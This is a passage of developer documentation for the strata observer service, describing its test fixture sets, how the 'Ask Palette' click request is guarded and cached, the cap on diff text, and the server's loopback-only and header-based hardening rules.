  published version 3.0.4 after the move. A finding wins, so the record is a drift. It
  has no newer version, and no pack of it is current.
- The set `moved-unchecked` names `moved-drift` in a file `base`. It holds the record of
  `wilma-gateway@3.0.4` with no finding, so its status is `not-on-this-cluster`. Strata
  could not read the upstream digest of `traefik`, so one cause of "Not checked" names the
  record. The filter "Not checked" shows the row of the record in the table.
- The set `no-records` is the output of the observer with no record. A test runs
  the observer on a stand-in and makes sure of this.
- The set `fleet` is the page of a set of three clusters in two projects. It holds
  `clusters.json`, `shared.json`, and the rules of the alerts. Each cluster has a set in
  `members/`, under its uid, that names a set of one cluster in a file `base`. The key of
  the project of `search` is refused, and one selector selects no cluster.
- In `fleet`, `quarry-1` runs the observer and holds the finding of `ok`. The copy of
  `wilma-gateway@3.1.2` on `ledger` differs from its record, so the row of `ledger` is
  `differs`. `ledger` also runs `edge-agent@1.0.0`, which has no record. The project
  `prod` has no shared version, because no check of `search` ended well since the restart.
- A test makes sure that each row of `fleet` is the row that the model gives for its
  cluster. The set of each cluster holds `member.json`, which no route serves: the project
  of the cluster, and `here` for the cluster of the observer. The test reads them there, so
  a wrong project or a wrong `here` in `clusters.json` fails it. The counts of `fleet` are
  the counts of the model too. `shared.json` is the list that the model gives for the
  clusters of the set.
- Two tests make sure that the events of a drift and of a newer version in each set are
  those of the model. The message of a drift is the sentence of the kind of its finding.
  Each row of `newer.json` that is new gives one event of its listing. The set holds no
  other event of a newer version.
- The sets `images`, `images-split`, `images-off`, and `images-unread` differ in
  `images.json`, the document `strata-observed/1`. `images` holds one moved tag, and
  `images-split` holds one tag with two digests. `images-off` has the state `off`.
  `images-unread` has the state `not-read`, after a refused read. See [The
  images](../reference/observer-api.md#the-images).
- `images` and `images-split` also hold the finding of the image, its event, and its
  profile. Apart from that finding and its count, a test makes sure that their profiles
  and their cluster are those of `ok`.
- The set `asks` names `ok` in a file `base`. Its `asks.json` holds one answer of
  each verdict on three moves: no error, a refusal, and a 403. The set
  `text-too-large` names `ok` and marks the text of two packs as too large. In the
  set `ok`, a click on a move gets its answer from `replies.json`, and a click on a
  move with no reply gets 404.
- The set `update-checks` names `ok` in a file `base`. Its `asks.json` holds the three
  answers of `asks`, each with the checks of the update that strata gives beside it. The
  move of `kubernetes` skips a minor version, because the registry gained 1.37.0 after the
  versions cycle. The answer for `traefik`, a refusal, names one required variable. The
  answer for `dex`, a 403, names two. See [Ask Palette about a move](../automation/observer.md#ask-palette-about-a-move).
- The set `profile-checks` names `ok` in a file `base`. Its `profiles.json` gives the moves
  of two profiles the checks of strata. The versions cycle read `kubernetes` 1.37.0, and the
  newest version `barney-base@1.6.0` moves the pack to it. The move skips a minor version and
  adds two required variables, and the move of `wilma-gateway` adds one. Its `newer.json`,
  `cluster.json`, `replies.json`, and `diffs.json` agree with the move of `kubernetes`. See
  [The move to a newer profile version](../automation/observer.md#the-move-to-a-newer-profile-version).
- Each set holds the diff of each side of a move that the page asks for. The model makes the
  row of `newer.json` and the diff of its newer side from one compare. So a test compares the
  two: the flags, the impact, the counts, and the two versions of the build. It compares the
  diff of the newest side with the pack of the move of the profile. On a newer side, the page
  shows the table "The build of the pack" above the tabs.
- The file `alerts.json` is the answer of `/v1/alerts`. A set can lack it: the page is then
  the page of an observer that started without `--alerts`. The set `alerts` names `ok`
  and holds seven rules, in the four states. A test gives the same rules to the real
  engine, with the findings and the newer versions of `ok`. It checks that each state is
  the one that the engine gives. The set `alerts-unset` names `ok` and holds the answer
  of an observer with no alert.
- Each tone of [the splash](#the-splash) has a set. The set `quiet` shows `calm`: it is
  the one set with a good check, with no finding, no cause, and no failed read. The set
  `first-load` shows `build`. The sets `no-records` and `images-off` show `off`. The sets
  `stale-unchecked` and `images-unread` show `warn`, and `lost-unchecked` shows `lost`.
- The page shows "This page lost its line to the observer" only when the first read of the
  routes fails, so no set shows it. A test of `internal/web` makes the routes fail.

A test decodes each file of each set into the type of its route, and it refuses a
field that the type lacks. So the test data always agrees with the API. When `node` is on
the `PATH`, `go test` also renders each screen of each set with the scripts of the
screens. It fails on a screen that throws, and on a value that reaches the page as
markup. It skips these tests when `node` is not there. It cannot see the layout, so a
person checks the render.

## The click

The server takes two `POST` requests: the click "Ask Palette" on one move, and the
click "Check now" on one cycle. This section gives the first. [Check
now](../reference/observer-api.md#check-now) gives the second. The code of the
observer sends no HTTP `POST` to Palette. Palette gets its question from `strata`,
which `internal/runner` starts.

- **A method for each route.** A `Route` holds a pattern, a method, and a tier. The
  table of routes in `internal/api/api.go` gives each route one method. It is `GET`,
  except for the two clicks. A path with no route takes `GET`. A test sends the other
  method to the two clicks and to `/v1/asks`.
- **The guard.** It checks the `Host` first (`421`), then the method (`405` with
  `Allow`), and then, for a `POST`, the header `Sec-Fetch-Site` (`403`). The body of
  each refusal has a fixed text. The header stops a page of another origin in the
  browser of a person: such a page sends another value, or none. It stops no other
  client, so the access still depends on `create` on `pods/portforward`.
- **The slot.** `Observer.Ask` takes the versions slot with `acquire`. So no versions
  cycle moves the pin while Palette answers, and the click waits for a versions cycle
  that runs. The limit is `detailTimeout`, 50 seconds. A stop or the limit gives `503`, and
  another error gives `502`. A click that waited reads the answers again, so two
  clicks on one move send one question.
- **The question.** `Ask` finds the pin of the move in the last good versions cycle.
  Without one, the observer does not know the move, and the answer is `404`. Then
  `askPalette` writes the record of the profile to the directory of a cycle. It runs
  `behind <record> --pin <layer>/<name> --json --compact -q` once, with no
  `--no-impact`.
- **The runner.** It allows `--pin` for `behind` only, and `--full` for `compare` and
  `verify` only. It refuses a `behind` run with neither `--no-impact` nor `--pin`. So
  a cycle cannot ask Palette.
- **The answer.** `model.AnswerOf` reads the pin of the document.
  `bump.paletteValidation` gives `no-error` when its field `accepts` is true, and
  `refuses` with its `errors` otherwise. A pin with an `error`, a
  `paletteValidationError`, a document without the pin, or a run that failed gives
  `no-answer`. Only the status of the failure leaves:
  `docs.StatusOf` reads `HTTP <status>` at the start of the reason and nothing else.
  The reason can hold the body of an answer of Palette.
- **The memory.** `Observer.asks` maps a profile and a move to its `Answer`. The key of
  the move holds the version of the `strata` binary, as the cache of moves does.
  `Answered` is true for `no-error` and `refuses` only, and `Ask` returns such an answer
  with no question. The memory keeps a `no-answer` too, so that `/v1/asks` shows its
  status, and the next click replaces it.
- **The prune.** `pruneMoves` drops each answer whose move the versions cycle no longer
  reports, so a pin that moves drops its answer. The state holds no answer, and a
  restart deletes all of them.
- **The log.** One line `ask` holds the verdict and the status. It holds no profile, no
  pack, and no message.

## The text of a diff

- **The cycles ask for it.** The content cycle passes `--full` to `verify`, and to the
  `compare` of each cluster side. The versions cycle passes it to the `compare` of a
  move.
- **It stays in memory.** `docs.Values.Unified` and `docs.Manifest.Unified` hold the
  text. No type of the summary tier has a field for it, so the summary, the state, and
  the log hold none. A test adds a marker to the text. It then searches each summary
  route, `/v1/asks`, the state, and the log for the marker.
- **The cap.** `maxText` in `internal/check` is 256 KiB. The pod has a memory limit of
  512 Mi, and the cap keeps the text inside it. After each read of a diff,
  `Diff.CapText` counts, for each pack, the bytes of `values.unified` and of each
  `manifests[].unified`. A pack above the cap loses all of its text, and
  `Pack.TextTooLarge` is true. A pack at the cap keeps its text.
- **`TextTooLarge` is a field of the observer.** It has the tag `json:"-"`. A document
  of `strata` never sets it, and the observer never writes it to a document. The view
  of the API copies it to `textTooLarge`.

## What no answer carries

[The API of the observer](../reference/observer-api.md#what-no-answer-carries) lists the fields that no
answer carries. The allow-list of `internal/docs` has no field for them. The bytes
can reach memory, but they reach no type of the observer. So no answer and no log
carries them.

The summary tier uses types of its own. None of them has a field of the type
`docs.Leaf`, so the compiler refuses a value there. A test examines the types.

The API key stays in the environment of the process. It goes to no answer and
to no log. No route shows the environment, and there is no `/debug`. The server
writes no request log, because a path can hold the name of a profile.

## The rules of the server

- **Loopback only.** `--listen` takes an IP address that is a loopback address.
  With any other value, `serve` exits 2 with a message, and the server binds nothing.
- **A loopback Host.** The server refuses a request whose `Host` is not
  `localhost` or a loopback address, with any port. It answers `421`. A person
  can choose the local port of a port-forward, so the port can be any port. The
  rule stops DNS rebinding from a page in the browser of the person.
- **Four headers on each answer,** also on `403`, `404`, `405`, and `421`:

  ```text
  Content-Security-Policy: default-src 'none'; script-src 'self'; style-src 'self'; font-src 'self'; img-src 'self'; connect-src 'self'; base-uri 'none'; form-action 'none'; frame-ancestors 'none'
  X-Content-Type-Options: nosniff
  Referrer-Policy: no-referrer
  Cache-Control: no-store
  ```

- **Four timeouts.** The server sets `ReadHeaderTimeout`, `ReadTimeout`,
  `WriteTimeout`, and `IdleTimeout`.
- **Three HTTP clients.** The `health` check in `internal/api` calls a loopback
  address, and the read of the pods in `internal/kube` calls the API server. The alerts
  in `internal/alert` send a message to a webhook. The code sends no HTTP `POST` to
  Palette. Only `internal/api`, `internal/kube`, and `internal/alert/send.go` import
  `net` or `net/http`. A test makes sure of each rule.
- **Two files name the method `POST`.** The server takes two `POST` requests,
  and `internal/api/api.go` names the method for both routes. `internal/alert/send.go`
  names it for the message to a webhook. No other file of the observer holds the
  method. A test makes sure of it.
